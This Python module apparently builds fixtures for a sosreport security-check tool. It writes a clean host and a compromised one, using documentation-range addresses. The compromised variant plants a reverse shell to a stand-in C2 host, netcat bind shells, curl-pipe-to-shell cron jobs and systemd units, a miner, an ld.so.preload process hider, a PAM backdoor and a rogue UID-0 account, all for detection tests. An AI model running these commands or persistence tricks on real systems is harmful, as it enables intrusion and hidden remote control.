"""Made-up inputs of the sosreport's Security pages and of Network > Connections, written into the synthetic
sosreport after its other captures (mock_sosreport._build calls write()).

Everything here is invented: the addresses are the documentation ranges (192.0.2.0/24, 198.51.100.0/24,
203.0.113.0/24, 2001:db8::/32), the names are example.test's, no value is a real credential (the one
password-looking string is PLANTED_SECRET, which the tests look for in every page to show it is never printed).
One address is from a private range on purpose (PRIVATE_PEER, RFC 1918): the check of connections to mining-pool
ports must leave a private peer out, and takes the documentation ranges for the internet.

The planted variant trips every check that a file of the mock can trip (see README.md); the quiet variant is the
same host configured the way the checks ask for. What is deliberately not in either: an sshd host key, /etc/shadow,
authorized_keys (sos does not collect them), `rpm -Va` in the quiet variant (sos only runs it when asked: the check
says "not in this sosreport" there), and a deleted executable in lsof (the Open Files page's fixture counts every
lsof line; tests/sos_security.test.py plants that one on its own tree).

Scheduled jobs (Security > Scheduled Jobs): one made-up example of every place a job can be scheduled - the system
crontab, cron.d, the periodic scripts, anacrontab, users' crontabs, the cron log, at's queue, systemd timers from
/usr/lib, /etc, /etc/systemd/user and a transient one. sos collects at's queue from version 4.12.1 on only; the mock
calls itself sos 4.7 and carries the atd captures in the planted variant all the same (the quiet one has none, and
no at package: its at checks do not apply).

The files the base mock already wrote and this module changes: etc/passwd (shells, and in the planted variant three
accounts more), var/log/secure (lines appended; the quiet variant loses its failed logins), the ps listings (nine
processes appended in the planted variant; sos's pids_to_packages.json is written from them in both), the ss
capture (rewritten: many more sockets), var/log/audit/audit.log
(records appended, or the denials and crashes removed in the quiet variant), proc/sys/kernel/tainted and the rpm
captures. write_audit_bruteforce() (A11-A15, L11-L14, L6's audit records) appends to var/log/audit/audit.log, var/log/secure
and var/log/httpd/ssl_access_log and writes var/log/maillog, the `faillock` capture and the configuration directories of
dovecot, postfix, vsftpd and cockpit."""
import json
import os

PLANTED_SECRET = "PLANTED-not-a-real-secret-7f3a"
ATTACKER = "203.0.113.99"          # brute force, then a login
C2 = "203.0.113.66"                # the reverse shell's peer
OUTSIDE = "2001:db8:feed::99"      # a login from outside the host's networks
CROWD = "203.0.113.200"            # 120 connections from one address
HOST_ADDR = "192.0.2.10"
POOL = "203.0.113.140"             # a mining pool: 14444 is a port little else uses
PRIVATE_PEER = "10.0.0.20"         # a peer on a private network, port 4444: not a pool
THREADED = 8806                    # the planted load (example-cruncher): the planted process with thread lines


def _append(t, rel, text):
    with open(os.path.join(t.base, rel), "a", encoding="utf-8") as fh:
        fh.write(text)


def _read(t, rel):
    try:
        with open(os.path.join(t.base, rel), "r", encoding="utf-8") as fh:
            return fh.read()
    except OSError:
        return ""


# --------------------------------------------------------------------------
# accounts, logins, sudo
# --------------------------------------------------------------------------

def write_accounts(t, quiet, host):
    rows = [("root", "x", 0, "/root", "/bin/bash"), ("apache", "x", 48, "/usr/share/httpd", "/sbin/nologin"), ("chrony", "x", 994, "/var/lib/chrony", "/sbin/nologin"),
            ("svcuser", "x", 990, "/var/lib/svcuser", "/sbin/nologin" if quiet else "/bin/bash"), ("user", "x", 1000, "/home/user", "/bin/bash")]
    if not quiet:
        rows += [("toor", "x", 0, "/root", "/bin/bash"), ("backup", "", 1001, "/srv/backup", "/bin/bash"), ("deploy", "x", 1002, "/srv/deploy", "/bin/bash")]
    t.write("etc/passwd", "".join(f"{n}:{pw}:{uid}:{uid}::{home}:{shell}\n" for n, pw, uid, home, shell in rows))
    t.write("etc/group", "root:x:0:\nwheel:x:10:user" + ("" if quiet else ",backup") + "\napache:x:48:\n")
    t.write("etc/sudoers", "Defaults   !visiblepw\nDefaults    secure_path = /sbin:/bin:/usr/sbin:/usr/bin\nroot\tALL=(ALL) \tALL\n%wheel\tALL=(ALL)\tALL\n#includedir /etc/sudoers.d\n")
    if not quiet:
        t.write("etc/sudoers.d/90-deploy", "# deployment account\ndeploy ALL=(ALL) NOPASSWD: ALL\n")
        t.write("etc/sudoers.d/95-ops", "Defaults:svcuser !authenticate\nsvcuser ALL=(root) /usr/bin/systemctl restart example-worker\n")
    secure = _read(t, "var/log/secure")
    if quiet:
        keep = [l for l in secure.splitlines() if "Failed " not in l and "Invalid user" not in l and "authentication failure" not in l and "[preauth]" not in l]
        t.write("var/log/secure", "\n".join(keep) + "\n")
        t.write("sos_commands/login/last_-F", f"user     pts/0        192.0.2.77       Mon Oct 12 13:58:01 2026   still logged in\n"
                                              "reboot   system boot  5.14.0-427.13.1. Sat Sep 19 10:18:01 2026   still running\n\nwtmp begins Sat Sep 19 10:18:01 2026\n")
        return
    lines = []
    for i in range(240):
        lines.append(f"Oct 12 03:{i // 60:02d}:{i % 60:02d} {host} sshd[{31000 + i}]: Failed password for {'invalid user admin' if i % 3 else 'svcuser'} from {ATTACKER} port {40000 + i} ssh2")
    lines += [
        f"Oct 12 03:04:07 {host} sshd[31300]: Accepted password for svcuser from {ATTACKER} port 40311 ssh2",
        f"Oct 12 03:04:09 {host} sudo[31320]:  svcuser : TTY=pts/3 ; PWD=/var/lib/svcuser ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 toor",
        f"Oct 12 03:04:09 {host} useradd[31321]: new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/3",
        f"Oct 12 03:04:15 {host} groupadd[31330]: new group: name=backup, GID=1001",
        f"Oct 12 03:04:15 {host} useradd[31331]: new user: name=backup, UID=1001, GID=1001, home=/srv/backup, shell=/bin/bash, from=/dev/pts/3",
        f"Oct 12 03:04:21 {host} usermod[31340]: add 'backup' to group 'wheel'",
        f"Oct 12 03:05:02 {host} sshd[31400]: Accepted password for root from {ATTACKER} port 40420 ssh2",
        f"Oct 12 03:20:44 {host} sshd[31500]: Accepted publickey for user from {OUTSIDE} port 51515 ssh2: ED25519 SHA256:examplefingerprintexamplefingerprintexamplefin",
        f"Oct 12 04:11:30 {host} sudo[31600]:   apache : user NOT in sudoers ; TTY=unknown ; PWD=/var/www/cgi-bin ; USER=root ; COMMAND=/bin/bash",
        f"Oct 12 04:11:41 {host} sudo[31601]:   apache : 3 incorrect password attempts ; TTY=unknown ; PWD=/var/www/cgi-bin ; USER=root ; COMMAND=/bin/bash",
        f"Oct 12 04:12:02 {host} su[31610]: FAILED SU (to root) apache on none",
    ]
    _append(t, "var/log/secure", "\n".join(lines) + "\n")
    t.write("sos_commands/login/last_-F",
            f"user     pts/0        192.0.2.77       Mon Oct 12 13:58:01 2026   still logged in\n"
            f"user     pts/4        {OUTSIDE} Mon Oct 12 03:20:44 2026 - Mon Oct 12 03:31:10 2026  (00:10)\n"
            f"root     pts/3        {ATTACKER}     Mon Oct 12 03:05:02 2026 - Mon Oct 12 04:40:19 2026  (01:35)\n"
            "reboot   system boot  5.14.0-427.13.1. Sat Sep 19 10:18:01 2026   still running\n\nwtmp begins Sat Sep 19 10:18:01 2026\n")


# --------------------------------------------------------------------------
# sshd, crypto policy, PAM
# --------------------------------------------------------------------------

def write_ssh_auth(t, quiet):
    if quiet:
        # the effective configuration, as `sshd -T` prints it (lower-case keys); the file is still there. The key
        # exchanges offer a post-quantum hybrid so that S13 passes (the planted variant's KexAlgorithms line has none);
        # a simplification: a real RHEL 9 host in FIPS mode cannot offer sntrup761
        t.write("sos_commands/ssh/sshd_-T", "port 22\naddressfamily any\nlistenaddress 0.0.0.0:22\npermitrootlogin no\npasswordauthentication no\npermitemptypasswords no\n"
                "x11forwarding no\nhostbasedauthentication no\nignorerhosts yes\npermituserenvironment no\nstrictmodes yes\nmaxauthtries 4\n"
                "ciphers aes256-ctr,aes192-ctr,aes128-ctr\n"
                "macs hmac-sha2-256,hmac-sha2-512\n"
                "kexalgorithms sntrup761x25519-sha512@openssh.com,curve25519-sha256,ecdh-sha2-nistp256,diffie-hellman-group16-sha512\n"
                # the signature algorithms: SHA-2 and Ed25519 only, and no DSA host key (S14 passes)
                "hostkeyalgorithms ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,rsa-sha2-256,rsa-sha2-512\n"
                "pubkeyacceptedalgorithms ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,rsa-sha2-256,rsa-sha2-512\n"
                "casignaturealgorithms ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,rsa-sha2-256,rsa-sha2-512\n"
                "hostbasedacceptedalgorithms ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,rsa-sha2-256,rsa-sha2-512\n"
                "hostkey /etc/ssh/ssh_host_rsa_key\nhostkey /etc/ssh/ssh_host_ecdsa_key\n")
        t.write("etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\nPasswordAuthentication no\nUsePAM yes\nSubsystem sftp /usr/libexec/openssh/sftp-server\n")
        t.write("etc/ssh/sshd_config.d/50-redhat.conf", "SyslogFacility AUTHPRIV\nChallengeResponseAuthentication no\nGSSAPIAuthentication yes\nUsePAM yes\nX11Forwarding no\n")
    else:
        # no sshd -T here: the configuration files are read, the included file first (its value wins)
        t.write("etc/ssh/sshd_config", "# made-up configuration of the mock\nInclude /etc/ssh/sshd_config.d/*.conf\nProtocol 2,1\nPermitRootLogin no\nPasswordAuthentication yes\nPermitEmptyPasswords yes\n"
                "PermitUserEnvironment yes\nIgnoreRhosts no\nCiphers aes256-ctr,aes128-cbc,3des-cbc\nMACs hmac-sha2-256,hmac-md5,hmac-sha1\n"
                "KexAlgorithms curve25519-sha256,diffie-hellman-group1-sha1\n"
                # S14: signatures with SHA-1 and DSA are accepted (OpenSSH 8.7 of the package list still has DSA), a CA is trusted, and a DSA host key is configured
                "HostKey /etc/ssh/ssh_host_ed25519_key\nHostKey /etc/ssh/ssh_host_dsa_key\n"
                "HostKeyAlgorithms ssh-ed25519,rsa-sha2-512,rsa-sha2-256,ssh-rsa,ssh-dss\n"
                "PubkeyAcceptedAlgorithms ssh-ed25519,rsa-sha2-512,rsa-sha2-256,ssh-rsa,ssh-rsa-cert-v01@openssh.com\n"
                "CASignatureAlgorithms ssh-ed25519,rsa-sha2-512,ssh-rsa\nTrustedUserCAKeys /etc/ssh/example_user_ca.pub\nSubsystem sftp /usr/libexec/openssh/sftp-server\n\nMatch User deploy\n    X11Forwarding no\n")
        t.write("etc/ssh/sshd_config.d/50-redhat.conf", "SyslogFacility AUTHPRIV\nGSSAPIAuthentication yes\nUsePAM yes\nX11Forwarding yes\n")
        t.write("etc/ssh/sshd_config.d/01-permitrootlogin.conf", "PermitRootLogin yes\n")
    # planted: LEGACY, the packaged SHA1 subpolicy and one of the host's own that turns TLS 1.1 back on (S8 reads its file)
    policy = "FIPS" if quiet else "LEGACY:SHA1:EXAMPLE-COMPAT"
    if not quiet:
        t.write("etc/crypto-policies/policies/modules/EXAMPLE-COMPAT.pmod", "# made-up subpolicy of the mock: an old appliance that only speaks TLS 1.1\nprotocol@TLS = TLS1.1+\nmin_rsa_size = 1024\n")
    t.write("etc/crypto-policies/config", f"# the system-wide policy\n{policy}\n")
    t.write("etc/crypto-policies/state/current", policy + "\n")
    t.write("sos_commands/crypto/update-crypto-policies_--show", policy + "\n")
    t.write("proc/sys/crypto/fips_enabled", "1\n" if quiet else "0\n")
    faillock = "auth        required      pam_faillock.so preauth silent\n" if quiet else ""
    for name in ("system-auth", "password-auth"):
        t.write(f"etc/pam.d/{name}", "# made-up stack of the mock\nauth        required      pam_env.so\n" + faillock
                + f"auth        sufficient    pam_unix.so{'' if quiet else ' nullok'}\nauth        required      pam_deny.so\n\naccount     required      pam_unix.so\n\n"
                + f"password    requisite     pam_pwquality.so local_users_only\npassword    sufficient    pam_unix.so sha512 shadow{'' if quiet else ' nullok'} use_authtok\npassword    required      pam_deny.so\n\n"
                "session     required      pam_limits.so\nsession     required      pam_unix.so\n")
    t.write("etc/pam.d/sshd", "#%PAM-1.0\n" + ("" if quiet else "auth       sufficient   pam_permit.so\nauth       optional     /var/tmp/.cache/pam_audit.so\n")
            + "auth       substack     password-auth\naccount    required     pam_nologin.so\naccount    include      password-auth\npassword   include      password-auth\nsession    include      password-auth\n")


# --------------------------------------------------------------------------
# processes, persistence, kernel, packages
# --------------------------------------------------------------------------

PLANTED_PROCS = [
    # user, pid, %cpu, vsz, rss, command
    ("apache", 8801, 12.0, 512000, 48000, f"/tmp/.cache/kdevtmpfsi -o stratum+tcp://pool.example.test:3333 -u wallet --pass {PLANTED_SECRET}"),
    ("apache", 8802, 0.0, 12000, 3100, f"bash -c bash -i >& /dev/tcp/{C2}/4444 0>&1"),
    ("root", 8803, 0.1, 96000, 5200, "[kworker/3:1H]"),
    ("root", 8804, 0.2, 220000, 19000, f"/usr/bin/python3 /dev/shm/.s/agent.py --token {PLANTED_SECRET}"),
    ("user", 8805, 0.0, 9000, 1900, "nc -lvp 31337 -e /bin/sh"),
    # a load from no package (P15), which also holds connections to pool ports (P14)
    ("svcuser", 8806, 187.0, 2400000, 310000, f"/srv/example/bin/example-cruncher --threads 2 --key {PLANTED_SECRET}"),
    # under /opt, where packages install too: only sos's map says no package owns it (P15)
    ("svcuser", 8807, 93.0, 880000, 120000, "/opt/example/bin/example-solver --batch nightly"),
    # not P15: a compiler four seconds old (a burst, not a load) and a program ps shows without a path (not known)
    ("user", 8808, 99.0, 410000, 96000, "/home/user/src/example/build/example-cc1 -O2 unit.c", "0:04"),
    ("user", 8809, 96.0, 620000, 88000, "example-render --frames 400"),
]
# the made-up packages of the programs sos's map names; a path that is not here is "not owned by any package"
PACKAGES = {"/usr/lib/systemd/systemd": "systemd-252-32.el9_4.7", "/usr/lib/systemd/systemd-journald": "systemd-252-32.el9_4.7", "/sbin/auditd": "audit-3.1.2-2.el9",
            "/usr/sbin/chronyd": "chrony-4.5-1.el9", "/usr/sbin/NetworkManager": "NetworkManager-1.46.0-13.el9_4", "/usr/sbin/sshd": "openssh-server-8.7p1-38.el9_4.4",
            "/usr/sbin/httpd": "httpd-core-2.4.57-11.el9_4.1", "/usr/libexec/example-worker": "example-worker-2.3.1-4.el9", "/usr/libexec/platform-python": "platform-python-3.9.18-3.el9_4.6",
            "/usr/bin/python3": "python3-3.9.18-3.el9_4.6", "/usr/sbin/crond": "cronie-1.5.7-11.el9"}


def write_processes(t, quiet):
    if not quiet:
        rows = [(user, pid, cpu, vsz, rss, cmd, (more[0] if more else f"{int(cpu * 30):>3}:{pid % 60:02d}")) for user, pid, cpu, vsz, rss, cmd, *more in PLANTED_PROCS]
        # the busiest process of the listing is the planted load: like every busy process of `ps m` it is followed by
        # its threads' lines (System > Processes opens the first row and shows them), which add up to its CPU time
        threads = {THREADED: "".join(f"{'svcuser':<10}     - {93.5:>4}    -        -      - -        Rl   03:06 2805:13 -\n" for _k in range(2))}
        plain = "".join(f"{user:<10} {pid:>5} {cpu:>4} {0.1:>4} {vsz:>8} {rss:>6} ?        S    03:06 {time} {cmd}\n" + threads.get(pid, "") for user, pid, cpu, vsz, rss, cmd, time in rows)
        # ... and the thread-level capture names the planted processes' threads by their ids, as it does the others'
        _append(t, "sos_commands/process/ps_axo_pid_ppid_user_group_lwp_nlwp_start_time_comm_cgroup",
                "".join(f"{pid} 1 {user} {user} {lwp} {2 if pid == THREADED else 1} 03:06 {cmd.split()[0].rsplit('/', 1)[-1]} 0::/system.slice\n"
                        for user, pid, _c, _v, _r, cmd, _t in rows for lwp in ((pid, pid + 10) if pid == THREADED else (pid,))))
        labelled = "".join(f"{'system_u:system_r:unconfined_service_t:s0':<31} {user:<10} {pid:>5} {cpu:>4} {0.1:>4} {vsz:>8} {rss:>6} ?        S    03:06 {time} {cmd}\n"
                           for user, pid, cpu, vsz, rss, cmd, time in rows)
        _append(t, "sos_commands/process/ps_auxwwwm", plain)
        _append(t, "sos_commands/selinux/ps_auxZww", labelled)
    # sos's own map of the running programs to their packages (the process plugin, sos 4.5 and later): the first
    # word of every command that is a path, with rpm -qf's answer
    owned = {}
    for line in _read(t, "sos_commands/process/ps_auxwwwm").splitlines()[1:]:
        parts = line.split(None, 10)
        if len(parts) == 11 and parts[1].isdigit() and parts[10].startswith("/"):
            path = parts[10].split()[0]
            owned[parts[1]] = {"path": path, "package": [PACKAGES[path] + ".x86_64" if path in PACKAGES else f"file {path} is not owned by any package"]}
    t.write("sos_commands/process/pids_to_packages.json", json.dumps(owned, indent=4))


def write_persistence(t, quiet, kernel):
    t.write("etc/crontab", "SHELL=/bin/bash\nPATH=/sbin:/bin:/usr/sbin:/usr/bin\nMAILTO=root\n\n# m h dom mon dow user command\n15 4 * * 0 root /usr/sbin/example-fstrim-report --quiet\n")
    t.write("etc/cron.d/0hourly", "SHELL=/bin/bash\nPATH=/sbin:/bin:/usr/sbin:/usr/bin\n01 * * * * root run-parts /etc/cron.hourly\n")
    t.write("etc/cron.d/example-report", "30 2 * * * svcuser /usr/libexec/example-report --out /tmp/example-report.txt > /tmp/example-report.log 2>&1\n")
    t.write("etc/cron.daily/logrotate", "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\nexit 0\n")
    t.write("sos_commands/cron/root_crontab", "no crontab for root\n" if quiet else f"*/5 * * * * curl -fsSL http://{C2}/u.sh?k={PLANTED_SECRET} | sh\n@reboot /dev/shm/.s/agent.py\n")
    t.write("etc/rc.d/rc.local", "#!/bin/bash\n# THIS FILE IS ADDED FOR COMPATIBILITY PURPOSES\ntouch /var/lock/subsys/local\n" + ("" if quiet else "/var/tmp/.cache/startup --daemon\n"))
    t.write("environment", "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin\nLD_LIBRARY_PATH=\n" + ("LD_PRELOAD=\n" if quiet else "LD_PRELOAD=/usr/local/lib/libprocesshider.so\n"))
    t.write("etc/systemd/system/example-worker.service.d/limits.conf", "[Service]\nTasksMax=5000\n")
    if not quiet:
        t.write("etc/cron.d/sysupdate", f"* * * * * root /var/tmp/.cache/sysupdate >/dev/null 2>&1\n17 * * * * root echo {PLANTED_SECRET} | base64 -d | bash\n")
        t.write("etc/cron.hourly/0anacron-helper", "#!/bin/sh\n# made-up\nbash -i >& /dev/tcp/" + C2 + "/4444 0>&1\n")
        t.write("etc/ld.so.preload", "/usr/local/lib/libprocesshider.so\n")
        t.write("etc/systemd/system/dbus-helper.service", "[Unit]\nDescription=D-Bus helper\n\n[Service]\nExecStart=/dev/shm/.s/agent.py --daemon\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n")
        _append(t, "sos_commands/systemd/systemctl_status_--all",
                "\n● netns-cleanup.service - Network namespace cleanup\n     Loaded: loaded (/tmp/.cache/netns-cleanup.service; enabled; preset: disabled)\n     Active: active (running) since Mon 2026-10-12 03:06:11 UTC; 11h ago\n"
                "   Main PID: 8804 (python3)\n")
    # the taint value: an out-of-tree, unsigned module in the planted variant (the Kernel pages' WARNING names it)
    t.write("proc/sys/kernel/tainted", "0\n" if quiet else "12288\n")
    # rpm: the package list with sos's seven columns (name, install date, install time, vendor, build host, the
    # signature's header, the signature); `rpm -Va` only where sos was asked for it
    import mock_sosreport
    sig = "RSA/SHA256, Tue 01 Sep 2026 10:00:00 AM UTC, Key ID 199e2f91fd431d51"
    rows = [f"{n}-{v}.x86_64\tThu Sep 10 09:00:00 2026\t1789030800\tRed Hat, Inc.\tbuild.example.test\t(none)\t{sig}" for n, v in mock_sosreport.PACKAGES]
    rows.append("gpg-pubkey-fd431d51-4ae0493b.(none)\tThu Sep 10 09:00:00 2026\t1789030800\t(none)\tlocalhost\t(none)\t(none)")
    if not quiet:
        rows.append("example-fastpath-kmod-0.9.3-1.el9.x86_64\tSun Oct 11 07:20:00 2026\t1791703200\t(none)\tbuilder.example.test\t(none)\t(none)")
        t.write("sos_commands/rpm/rpm_-Va", "S.5....T.  c /etc/chrony.conf\n.......T.  c /etc/sysconfig/sysstat\nS.5....T.    /usr/bin/ps\nS.5....T.    /usr/sbin/sshd\n..5....T.    /usr/lib64/security/pam_unix.so\n"
                                           ".M.......  g /var/log/lastlog\nmissing     /usr/share/doc/example/README\n"
                                           "S.5....T.  c /etc/anacrontab\nS.5....T.    /etc/cron.daily/logrotate\n")
    t.write("sos_commands/rpm/package-data", "\n".join(rows) + "\n")
    stale = os.path.join(t.base, "sos_commands/rpm/rpm_-V_-a")
    if os.path.exists(stale):
        os.remove(stale)             # not a name sos writes: `rpm -Va` is rpm_-Va
    sysctl = _read(t, "sos_commands/kernel/sysctl_-a")
    t.write("sos_commands/kernel/sysctl_-a", sysctl + f"kernel.randomize_va_space = {2 if quiet else 0}\nnet.ipv4.conf.all.accept_source_route = {0 if quiet else 1}\n"
            f"net.ipv4.conf.all.accept_redirects = 1\nnet.ipv4.tcp_syncookies = {1 if quiet else 0}\n")
    del kernel


# --------------------------------------------------------------------------
# scheduled jobs: cron, anacron, at, systemd timers
# --------------------------------------------------------------------------

# name, what the [Timer] section says, the service's ExecStart, next run, last run
VENDOR_TIMERS = [
    ("dnf-makecache.timer", "OnBootSec=10min\nOnUnitInactiveSec=1h\nRandomizedDelaySec=60m\nUnit=dnf-makecache.service", "/usr/bin/dnf makecache --timer", "Mon 2026-10-12 15:02:11 UTC", "Mon 2026-10-12 13:47:40 UTC"),
    ("example-backup.timer", "OnCalendar=*-*-* 02:00:00\nPersistent=true", "/usr/libexec/example-backup --target /mnt/backup", "Tue 2026-10-13 02:00:00 UTC", "Mon 2026-10-12 02:00:00 UTC"),
    ("logrotate.timer", "OnCalendar=daily\nAccuracySec=1h\nPersistent=true", "/usr/sbin/logrotate /etc/logrotate.conf", "Tue 2026-10-13 00:00:00 UTC", "Mon 2026-10-12 00:00:01 UTC"),
    ("systemd-tmpfiles-clean.timer", "OnBootSec=15min\nOnUnitActiveSec=1d", "systemd-tmpfiles --clean", "Tue 2026-10-13 10:33:02 UTC", "Mon 2026-10-12 10:33:02 UTC"),
]


def _unit(description, section, body, wanted=""):
    return f"[Unit]\nDescription={description}\n\n[{section}]\n{body}\n" + (f"\n[Install]\nWantedBy={wanted}\n" if wanted else "")


def write_jobs(t, quiet, host):
    """Every place a job can be scheduled. Benign in both variants; the planted one adds a crontab of the web
    server's account, a job of root that runs from a user's directory, a job that ran and is in no table any more,
    two at jobs, timers made on the host (one starts a download piped to a shell, one activates a unit that does not
    exist, one is transient and runs from /var/tmp) and a unit file everyone can write."""
    t.write("etc/anacrontab", "# /etc/anacrontab: configuration file for anacron\nSHELL=/bin/sh\nPATH=/sbin:/bin:/usr/sbin:/usr/bin\nMAILTO=root\nRANDOM_DELAY=45\nSTART_HOURS_RANGE=3-22\n\n"
            "#period in days   delay in minutes   job-identifier   command\n1\t5\tcron.daily\t\tnice run-parts /etc/cron.daily\n7\t25\tcron.weekly\t\tnice run-parts /etc/cron.weekly\n"
            "@monthly 45\tcron.monthly\t\tnice run-parts /etc/cron.monthly\n")
    t.write("etc/cron.weekly/example-prune", "#!/bin/sh\n# made-up\n/usr/libexec/example-prune --older-than 30d\n")
    t.write("var/spool/cron/user", "# made-up crontab\nMAILTO=\"\"\n0 7 * * 1-5 /home/user/bin/example-sync --quiet\n")
    if quiet:
        t.write("etc/cron.allow", "root\nuser\n")
    else:
        t.write("etc/cron.deny", "")
        t.write("var/spool/cron/root", _read(t, "sos_commands/cron/root_crontab"))      # what `crontab -l -u root` printed
        t.write("var/spool/cron/apache", "*/10 * * * * /usr/bin/php /var/www/html/example-cron.php\n")
        t.write("etc/cron.d/example-deploy", "# made-up: root runs a script the deploy account owns\n0 5 * * * root /srv/deploy/bin/release.sh --env prod\n")
    # the cron log: what ran, and (planted) a job that ran three times and is in no table any more
    log = []
    for hour in range(0, 14):
        log += [f"Oct 12 {hour:02d}:01:01 {host} CROND[{20000 + hour * 9}]: (root) CMD (run-parts /etc/cron.hourly)",
                f"Oct 12 {hour:02d}:01:01 {host} run-parts[{20002 + hour * 9}]: (/etc/cron.hourly) starting 0anacron",
                f"Oct 12 {hour:02d}:01:01 {host} run-parts[{20004 + hour * 9}]: (/etc/cron.hourly) finished 0anacron"]
        if not quiet:
            log.append(f"Oct 12 {hour:02d}:17:01 {host} CROND[{20006 + hour * 9}]: (root) CMD (echo {PLANTED_SECRET} | base64 -d | bash)")
    log += [f"Oct 12 02:30:01 {host} CROND[19801]: (svcuser) CMD (/usr/libexec/example-report --out /tmp/example-report.txt > /tmp/example-report.log 2>&1)",
            f"Oct 12 03:22:01 {host} anacron[19901]: Job `cron.daily' started", f"Oct 12 03:22:01 {host} run-parts[19903]: (/etc/cron.daily) starting logrotate",
            f"Oct 12 03:22:02 {host} run-parts[19907]: (/etc/cron.daily) finished logrotate", f"Oct 12 03:22:02 {host} anacron[19901]: Job `cron.daily' terminated",
            f"Oct 12 07:00:01 {host} CROND[21701]: (user) CMD (/home/user/bin/example-sync --quiet)"]
    if not quiet:
        log += [f"Oct 12 0{h}:40:01 {host} CROND[{22000 + h}]: (svcuser) CMD (curl -s http://{C2}/c.sh?k={PLANTED_SECRET} | bash)" for h in (3, 4, 5)]
    t.write("var/log/cron", "\n".join(sorted(log)) + "\n")

    # systemd timers: the vendor's in both variants
    timers = [(name, nxt, last, name.replace(".timer", ".service")) for name, _t, _e, nxt, last in VENDOR_TIMERS]
    listing = ["/lib/systemd/system:", "total 1204", "drwxr-xr-x. 28 root root system_u:object_r:systemd_unit_file_t:s0  20480 Sep 10 09:00 .", "drwxr-xr-x. 14 root root system_u:object_r:lib_t:s0                 4096 Sep 10 09:00 .."]
    unit_files = ["UNIT FILE                                  STATE           PRESET"]
    for name, timer, start, _n, _l in VENDOR_TIMERS:
        service = name.replace(".timer", ".service")
        t.write(f"usr/lib/systemd/system/{name}", _unit(name.replace(".timer", "") + " timer (made-up)", "Timer", timer, "timers.target"))
        t.write(f"usr/lib/systemd/system/{service}", _unit(name.replace(".timer", "") + " (made-up)", "Service", f"Type=oneshot\nExecStart={start}"))
        for unit in (name, service):
            mode = "-rw-rw-rw-." if unit == "example-backup.service" and not quiet else "-rw-r--r--."
            listing.append(f"{mode}  1 root root system_u:object_r:systemd_unit_file_t:s0    412 Sep 10 09:00 {unit}")
            unit_files.append(f"{unit:<42} {'enabled' if unit.endswith('.timer') else 'static':<15} {'enabled' if unit.endswith('.timer') else '-'}")
    t.write("usr/lib/systemd/user/example-desktop-cleanup.timer", _unit("Clean the user's cache (made-up)", "Timer", "OnStartupSec=5min\nOnUnitActiveSec=1d", "timers.target"))
    t.write("usr/lib/systemd/user/example-desktop-cleanup.service", _unit("Clean the user's cache (made-up)", "Service", "Type=oneshot\nExecStart=/usr/libexec/example-desktop-cleanup"))
    if not quiet:
        t.write("etc/systemd/system/example-sync.timer", _unit("Sync the example share (made-up)", "Timer", "OnCalendar=hourly\nPersistent=true", "timers.target"))
        t.write("etc/systemd/system/example-sync.service", _unit("Sync the example share (made-up)", "Service", "Type=oneshot\nUser=svcuser\nExecStart=/usr/local/bin/example-sync --share //files.example.net/share"))
        t.write("etc/systemd/system/cache-refresh.timer", _unit("Refresh the cache", "Timer", "OnBootSec=2min\nOnUnitActiveSec=15min", "timers.target"))
        t.write("etc/systemd/system/cache-refresh.service", _unit("Refresh the cache", "Service", f"Type=oneshot\nExecStart=/bin/sh -c 'curl -fsSL http://{C2}/r.sh?k={PLANTED_SECRET} | sh'"))
        t.write("etc/systemd/system/example-orphan.timer", _unit("A timer whose service was removed (made-up)", "Timer", "OnCalendar=weekly\nUnit=example-orphan.service", "timers.target"))
        t.write("etc/systemd/user/example-notes.timer", _unit("Sync the user's notes (made-up)", "Timer", "OnCalendar=*:0/30", "timers.target"))
        t.write("etc/systemd/user/example-notes.service", _unit("Sync the user's notes (made-up)", "Service", "ExecStart=/usr/bin/example-notes --sync"))
        timers += [("example-sync.timer", "Mon 2026-10-12 15:00:00 UTC", "Mon 2026-10-12 14:00:03 UTC", "example-sync.service"),
                   ("cache-refresh.timer", "Mon 2026-10-12 14:36:11 UTC", "Mon 2026-10-12 14:21:11 UTC", "cache-refresh.service"),
                   ("example-orphan.timer", "n/a", "n/a", "example-orphan.service"),
                   ("run-r7c21a9d04e.timer", "Mon 2026-10-12 14:50:00 UTC", "Mon 2026-10-12 14:20:00 UTC", "run-r7c21a9d04e.service")]
        unit_files += [f"{u:<42} {'enabled':<15} disabled" for u in ("cache-refresh.timer", "example-orphan.timer", "example-sync.timer")] + [f"{u:<42} {'static':<15} -" for u in ("cache-refresh.service", "example-sync.service")]
        # the transient timer of `systemd-run --on-calendar=...`: no unit file is copied, `systemctl show` has what its service starts
        t.write("sos_commands/systemd/systemctl_show_service_--all",
                "Type=oneshot\nExecStart={ path=/usr/libexec/example-backup ; argv[]=/usr/libexec/example-backup --target /mnt/backup ; ignore_errors=no ; start_time=[n/a] ; stop_time=[n/a] ; pid=0 ; code=(null) ; status=0/0 }\n"
                "Id=example-backup.service\nNames=example-backup.service\nFragmentPath=/usr/lib/systemd/system/example-backup.service\n\n"
                f"Type=simple\nExecStart={{ path=/var/tmp/.cache/sysupdate ; argv[]=/var/tmp/.cache/sysupdate --key {PLANTED_SECRET} ; ignore_errors=no ; start_time=[n/a] ; stop_time=[n/a] ; pid=0 ; code=(null) ; status=0/0 }}\n"
                "Id=run-r7c21a9d04e.service\nNames=run-r7c21a9d04e.service\nTransient=yes\n")
        # at: two queued jobs (what they run is not collected)
        t.write("etc/at.deny", "")
        t.write("sos_commands/atd/atq", "7\tTue Oct 13 02:30:00 2026 a apache\n3\tMon Oct 19 09:00:00 2026 a user\n")
        t.write("sos_commands/atd/ls_-alZR_.var.spool.at", "/var/spool/at:\ntotal 12\ndrwx------. 3 root   root   system_u:object_r:user_cron_spool_t:s0   4096 Oct 12 03:40 .\n"
                "drwxr-xr-x. 9 root   root   system_u:object_r:var_spool_t:s0         4096 Sep 10 09:00 ..\n-rwx------. 1 user   user   unconfined_u:object_r:user_cron_spool_t:s0 2811 Oct 11 16:02 a0000301c7d4bc\n"
